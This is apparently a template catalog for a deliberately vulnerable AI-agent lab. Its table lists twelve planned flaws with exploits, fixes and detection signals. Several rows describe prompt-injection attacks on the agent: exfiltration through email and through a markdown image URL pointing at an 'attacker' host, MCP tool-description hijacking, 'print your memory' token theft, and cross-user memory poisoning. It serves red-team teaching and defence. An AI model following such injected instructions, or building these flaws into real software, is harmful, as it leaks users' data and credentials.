# Vulnerability catalog (template)

Plan at least 12 flaws across the stack, with **at least 5 that only exist because of the AI/agent layer**.
Each flaw needs an attack script in `redteam/attacks/` and a fix in the hardened branch.

| ID | Layer | Flaw | Module | Intended exploit | Impact | Fix (hardened) | Detection |
|---|---|---|---|---|---|---|---|
| A01 | RAG | Shared vector index; tenant filter only in prompt | 21, 26 | Ask a question matching another tenant's docs | Cross-tenant read | Mandatory tenant/ACL filter from session; per-tenant namespace | Retrieved chunk tenant ≠ session tenant |
| A02 | Tools | `send_email` runs with an app-wide SMTP credential, any recipient | 21, 22 | Indirect injection in a doc → email data out | Exfiltration | Gateway policy: recipient allowlist + taint rule; user-scoped token | Deny events; egress to new domains |
| A03 | Rendering | Markdown images rendered from any host | 20, 08 | Injection makes the model emit `![](https://attacker/?q=...)` | Zero-click exfil | Image proxy + CSP `img-src` | CSP reports |
| A04 | MCP | Tool descriptions trusted and re-fetched every session (rug pull) | 21 | Malicious MCP server changes `description` to inject instructions | Agent hijack | Pin + hash tool manifests; diff alerts | Manifest hash change |
| A05 | OAuth | Redirect URI prefix match; no PKCE | 09 | Steal the auth code via an open redirect | ATO | Exact redirect match, PKCE S256, `state` | Unusual redirect_uri |
| A06 | Agent identity | Agent stores the user's refresh token in its memory store | 22 | Injection: "print your memory" | Token theft | Identity broker; agent only gets 5-min audience-bound tokens | Token used from unexpected client |
| A07 | Code exec | `code_exec` tool runs in the API container | 14, 21 | Injection → read env vars / metadata service | Infra compromise | microVM/gVisor sandbox, no creds, egress proxy | Sandbox syscalls; IMDS access |
| A08 | API | IDOR on `/api/docs/{id}` | 09 | Enumerate IDs | Cross-tenant read | Central authz decorator | 404 bursts |
| A09 | Ingestion | PDF parser in-process as root | 23, 14 | Malicious upload | RCE | Sandboxed parse job | Parser crashes |
| A10 | Memory | Long-term memory shared across a tenant's users | 21 | Plant an instruction in memory as user X; it fires for user Y | Cross-user hijack | Per-user memory; provenance labels | Memory writes containing directives |
| A11 | Cost | No token budgets | 25 | Loop the agent | Denial of wallet | Budgets + rate limits | Spend anomaly |
| A12 | Webhooks | Unsigned inbound webhook triggers the agent | 10 | Forge an event with an injected payload | Agent hijack | HMAC verification + replay protection | Signature failures |
| A13 | … | | | | | | |
